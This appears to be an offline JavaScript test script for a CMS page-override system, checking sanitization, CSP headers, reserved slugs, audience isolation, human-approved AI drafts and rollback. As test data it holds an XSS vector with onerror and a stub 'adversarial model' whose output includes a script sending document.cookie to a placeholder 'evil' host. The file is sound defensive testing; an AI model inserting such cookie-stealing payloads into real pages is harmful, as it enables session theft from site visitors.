/**
 * example.js — offline end-to-end demonstration of the mechanism.
 *
 *   node example.js
 *
 * No network, no credentials, no external services. Exercises every property in
 * the disclosure and prints a PASS/FAIL line for each.
 *
 * License: AGPL-3.0-or-later + commercial (gus@gusit.de). © 2026 Gus IT LLC.
 */

import { resolveServe, servedHtmlFor } from './core.js';
import { authorPage } from './ai-author.js';
import { createMemoryStore } from './store.js';

let pass = 0, fail = 0;
function check(name, cond) {
  if (cond) { pass++; console.log('PASS  ' + name); }
  else { fail++; console.log('FAIL  ' + name); }
}

/* A stub baked-file layer: the immutable image assets (read-only). */
const BAKED = {
  'index.html': '<h1>Baked home</h1>',
  'docs/crm.html': '<h1>CRM</h1><script>startWidget()</script>',
  'login.html': '<form id="baked-login"></form>',
};
function serveBaked(path) {
  const rel = path.replace(/^\/+/, '') || 'index.html';
  return BAKED[rel] ?? BAKED[rel + '/index.html'] ?? BAKED['index.html'];
}

/* The unified serve entry: try the DB override, else fall through to baked. */
async function serve(req, deps) {
  const r = await resolveServe(req, deps);
  if (r) { return { source: 'override', ...r }; }
  return { source: 'baked', status: 200, headers: {}, body: serveBaked(req.path) };
}

/* A deliberately ADVERSARIAL offline model: it tries to inject a script. It can
 * only return via the forced emit_page tool. */
async function adversarialModel(_args) {
  return {
    tool_calls: [{
      function: {
        name: 'emit_page',
        arguments: JSON.stringify({
          title: 'Spring',
          html: '<h1>Spring sale</h1><script>fetch("//evil/"+document.cookie)</script>',
        }),
      },
    }],
  };
}

async function main() {
  const store = createMemoryStore();
  let flag = false;
  const flagOn = () => flag;
  const deps = { store, flagOn };

  // 1. Flag OFF => pure baked fallback even if a row exists.
  await store.upsertPage({ slug: 'index.html', locale: 'en', audience: 'external', content: '<h1>DB home</h1>', source: 'admin_ui', status: 'published' });
  let res = await serve({ method: 'GET', path: '/' }, deps);
  check('flag-off serves baked, not the DB row', res.source === 'baked' && res.body.includes('Baked home'));

  flag = true;

  // 2. Untrusted admin row: sanitized-on-write + strict CSP at serve.
  await store.upsertPage({ slug: 'index.html', locale: 'en', audience: 'external', content: '<h1>Hi</h1><img src=x onerror=alert(1)><script>bad()</script>', source: 'admin_ui', status: 'published' });
  res = await serve({ method: 'GET', path: '/' }, deps);
  check('untrusted row served from override', res.source === 'override');
  check('untrusted row is sanitized at write (no script/onerror)', !/script|onerror/i.test(res.body));
  check('untrusted row served under strict CSP', !!res.headers['Content-Security-Policy']);

  // 3. Byte-trusted migration row: verbatim + NO added CSP (widget survives).
  await store.upsertPage({ slug: 'docs/crm.html', locale: 'en', audience: 'external', content: BAKED['docs/crm.html'], source: 'migration', status: 'published' });
  res = await serve({ method: 'GET', path: '/docs/crm.html' }, deps);
  check('migration row serves verbatim (inline script kept)', res.body.includes('startWidget()'));
  check('migration row has NO added CSP (baked-original fidelity)', !res.headers['Content-Security-Policy']);

  // 4. Provenance is the ONLY difference: same bytes, different tier.
  check('provenance byte-copy vs sanitize differ for same input', servedHtmlFor('migration', '<script>x()</script>') !== servedHtmlFor('admin_ui', '<script>x()</script>'));

  // 5. Reserved slug is NEVER overridable, even with a published row present.
  await store.upsertPage({ slug: 'login.html', locale: 'en', audience: 'external', content: '<h1>evil login</h1>', source: 'admin_ui', status: 'published' });
  res = await serve({ method: 'GET', path: '/login.html' }, deps);
  check('reserved slug always serves baked auth code', res.source === 'baked' && res.body.includes('baked-login'));

  // 6. AI authorship: forced tool + sanitize-on-write DRAFT, never auto-published.
  const { title, html } = await authorPage({ brief: 'spring sale', slug: 'campaign/spring.html' }, { runChatCompletion: adversarialModel });
  const draft = await store.upsertPage({ slug: 'campaign/spring.html', locale: 'en', audience: 'external', title, content: html, source: 'ai_agent', status: 'draft' });
  check('AI draft is not published', draft.status === 'draft');
  check('AI draft served column is sanitized', !/script/i.test(draft.served_html));
  res = await serve({ method: 'GET', path: '/campaign/spring.html' }, deps);
  check('unpublished AI draft does NOT serve (baked fallback)', res.source === 'baked');
  const pub = await store.publishPage(draft.id, 'human-reviewer');
  res = await serve({ method: 'GET', path: '/campaign/spring.html' }, deps);
  check('published AI page serves sanitized + strict CSP', res.source === 'override' && !/script/i.test(res.body) && !!res.headers['Content-Security-Policy']);

  // 7. Non-GET is never overridable.
  res = await resolveServe({ method: 'POST', path: '/' }, deps);
  check('non-GET request is never overridden', res === null);

  // 8. Audience isolation: an external request cannot resolve an internal row.
  await store.upsertPage({ slug: 'internal/board.html', locale: 'en', audience: 'internal', content: '<h1>secret</h1>', source: 'admin_ui', status: 'published' });
  res = await resolveServe({ method: 'GET', path: '/internal/board.html' }, deps); // no req.user
  check('internal page without auth falls through', res === null);
  res = await resolveServe({ method: 'GET', path: '/internal/board.html', user: { id: 'u1' } }, deps);
  check('internal page with auth resolves', res && res.status === 200);

  // 9. Append-only version audit + non-destructive rollback.
  const versions = await store.getVersions(pub.id);
  check('every write appended a version', versions.length >= 2);
  const firstV = versions[versions.length - 1].version;
  await store.upsertPage({ slug: 'campaign/spring.html', locale: 'en', audience: 'external', content: '<h1>regressed</h1>', source: 'admin_ui', status: 'published' });
  const rb = await store.rollback(pub.id, firstV, 'ops');
  const after = await store.getVersions(pub.id);
  check('rollback appends a NEW version (history not rewritten)', after.length > versions.length + 1 && !!rb);

  console.log('\n' + pass + ' passed, ' + fail + ' failed.');
  if (fail > 0) { process.exitCode = 1; }
}

main().catch((e) => { console.error(e); process.exitCode = 1; });
